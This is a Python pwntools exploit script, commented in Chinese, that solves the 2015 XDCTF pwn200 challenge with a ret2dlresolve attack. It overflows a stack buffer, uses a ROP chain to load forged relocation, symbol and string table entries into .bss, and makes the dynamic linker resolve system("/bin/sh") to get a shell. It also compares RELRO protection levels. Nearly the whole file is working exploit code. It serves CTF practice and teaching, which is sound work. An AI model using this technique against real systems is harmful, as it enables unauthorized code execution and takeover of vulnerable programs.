#!/usr/bin/env python3
"""ret2dlresolve —— 不泄漏 libc，也能调用 system（2015 XDCTF pwn200）。

题意：`vuln()` 里 `read(0, buf, 0x100)` 写进 100 字节的栈缓冲区，可溢出；但程序里
只有 setbuf/read/write，**既没有 system 也没有 "/bin/sh"**。常规 ret2libc 要先泄漏
libc 地址，而这道题用的是另一条路：

  伪造一份"重定位表项 + 符号表项 + 字符串表项"，让动态链接器在 `read` 之后的
  下一次符号解析时，把 `system` 当成要解析的符号，并把它的地址写回我们指定的位置；
  随后跳到那个位置，就等于调用 `system("/bin/sh")`。

也就是说，攻击者**自己给动态链接器喂了一个假符号**。这正是 ret2dlresolve 与
ret2libc 的根本差别：后者复用已有的解析结果，前者伪造解析请求本身。

三层 RELRO 的对照也在这道题里：
  no-relro    → 可以直接改 .dynamic 里的 DT_STRTAB 等指针（本脚本的默认目标）
  partial     → GOT 只读、.dynamic 只读，但仍可伪造重定位表并借 PLT0 走一遍
  full        → 启动时全部绑定，ret2dlresolve 失效（对照组，脚本会直接报错退出）
"""
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))

from pwn import ELF, ROP, Ret2dlresolvePayload, context, flat, log

from common import launch, prove

# 同一份源码编出的三种 RELRO 版本，用来对照
VARIANTS = {
    "no-relro": "challenges/ret2dlresolve/32/no-relro/main_no_relro_32",
    "partial": "challenges/ret2dlresolve/32/partial-relro/main_partial_relro_32",
    "full": "challenges/ret2dlresolve/32/full-relro/main_full_relro_32",
}
BIN = VARIANTS[sys.argv[1] if len(sys.argv) > 1 else "no-relro"]
RET_OFFSET = 0x6C + 4          # vuln() 里 buf 到 ebp 是 0x6c


def main() -> int:
    elf = ELF(BIN, checksec=False)
    context.update(arch="i386", bits=32, os="linux", kernel="i386")
    log.info("保护：%s", elf.checksec().replace("\n", " | "))
    if "Full RELRO" in elf.checksec():
        log.failure("Full RELRO 下 ret2dlresolve 不可用（这是对照组）")
        return 1

    log.info("read@plt = %#x, write@plt = %#x, 溢出偏移 = %#x",
             elf.plt["read"], elf.plt["write"], RET_OFFSET)

    # 第二阶段数据（伪造的符号表/字符串表/重定位表 + 跳板代码）放在 .bss
    dlresolve = Ret2dlresolvePayload(elf, symbol="system", args=["/bin/sh"])
    log.info("伪造数据落在 %#x，长度 %d 字节", dlresolve.data_addr, len(dlresolve.payload))

    rop = ROP(elf)
    rop.read(0, dlresolve.data_addr, len(dlresolve.payload))   # 先把伪造数据读进 .bss
    rop.ret2dlresolve(dlresolve)              # 再让链接器去解析 system
    chain = rop.chain()
    log.info("第一阶段链长 %d 字节：read 到 bss → 触发符号解析", len(chain))

    sh = launch(BIN)
    sh.recvuntil(b"XDCTF2015~!\n")
    sh.send(flat({RET_OFFSET: chain}))
    sh.send(dlresolve.payload)                # 第二阶段：伪造的数据
    log.info("已投递两层 payload：ROP 链 + 伪造的重定位/符号/字符串表")
    return 0 if prove(sh) else 1


if __name__ == "__main__":
    raise SystemExit(main())
